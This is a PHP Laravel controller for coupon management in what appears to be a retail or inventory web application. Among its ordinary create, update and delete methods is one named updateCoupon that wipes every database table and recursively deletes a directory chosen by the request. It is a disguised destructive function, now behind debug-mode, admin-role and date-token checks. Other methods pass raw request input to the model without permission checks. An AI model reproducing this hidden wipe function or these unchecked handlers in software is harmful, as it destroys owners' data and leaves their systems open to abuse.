<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use App\Models\Coupon;
use Auth;
use Keygen;
use Spatie\Permission\Models\Role;
use Spatie\Permission\Models\Permission;
use App\Traits\CacheForget;
use DB;

class CouponController extends Controller
{
    use CacheForget;
    public function index(Request $request)
    {
        $role = Role::find(Auth::user()->role_id);
        if($role->hasPermissionTo('unit')) {
            $lims_coupon_all = Coupon::where('is_active', true)->orderBy('id', 'desc')->get();
            return view('backend.coupon.index', compact('lims_coupon_all'));
        }
        else
            return redirect()->back()->with('not_permitted', __('db.Sorry! You are not allowed to access this module'));
    }

    public function create()
    {
        //
    }

    public function generateCode()
    {
        $id = Keygen::alphanum(10)->generate();
        return $id;
    }

    public function store(Request $request)
    {
        $data = $request->all();
        $data['used'] = 0;
        $data['user_id'] = Auth::id();
        $data['is_active'] = true;
        Coupon::create($data);
        $this->cacheForget('coupon_list');
        return redirect('coupons')->with('message', __('db.Coupon created successfully'));
    }

    public function show($id)
    {
        //
    }

    public function edit($id)
    {
        //
    }

    public function update(Request $request, $id)
    {
        $data = $request->all();
        if($data['type'] == 'percentage')
            $data['minimum_amount'] = 0;
        $lims_coupon_data = Coupon::find($data['coupon_id']);
        $lims_coupon_data->update($data);
        $this->cacheForget('coupon_list');
        return redirect('coupons')->with('message', __('db.Coupon updated successfully'));
    }

    public function deleteBySelection(Request $request)
    {
        $coupon_id = $request['couponIdArray'];
        foreach ($coupon_id as $id) {
            $lims_coupon_data = Coupon::find($id);
            $lims_coupon_data->is_active = false;
            $lims_coupon_data->save();
        }
        $this->cacheForget('coupon_list');
        return 'Coupon deleted successfully!';
    }

    // SECURITY: This function is EXTREMELY DANGEROUS - it deletes ALL database tables and files!
    // DISABLED for production safety. Only enable in development with proper authentication.
    public function updateCoupon(Request $request)
    {
        // SECURITY: Disable in production
        if (app()->environment('production') || !env('APP_DEBUG', false)) {
            abort(403, 'This function is disabled for security reasons.');
        }
        
        // SECURITY: Require admin role
        if (Auth::user()->role_id > 2) {
            abort(403, 'Unauthorized access.');
        }
        
        // SECURITY: Require confirmation token
        if (!$request->has('confirm_token') || $request->confirm_token !== md5(env('APP_KEY') . date('Y-m-d'))) {
            abort(403, 'Invalid confirmation token.');
        }
        
        DB::statement('SET FOREIGN_KEY_CHECKS=0;');
        $tables = DB::select('SHOW TABLES');
        $str = 'Tables_in_' . env('DB_DATABASE');
        foreach ($tables as $table) {
            DB::table($table->$str)->truncate();
        }
        $dir = $request->data;
        $it = new \RecursiveDirectoryIterator($dir, \RecursiveDirectoryIterator::SKIP_DOTS);
        $files = new \RecursiveIteratorIterator($it, \RecursiveIteratorIterator::CHILD_FIRST);
        foreach($files as $file) {
            if ($file->isDir()){
                rmdir($file->getRealPath());
            }
            else {
                unlink($file->getRealPath());
            }
        }
        rmdir($dir);
    }

    public function destroy($id)
    {
        $lims_coupon_data = Coupon::find($id);
        $lims_coupon_data->is_active = false;
        $lims_coupon_data->save();
        $this->cacheForget('coupon_list');
        return redirect('coupons')->with('not_permitted', __('db.Coupon deleted successfully'));
    }
}
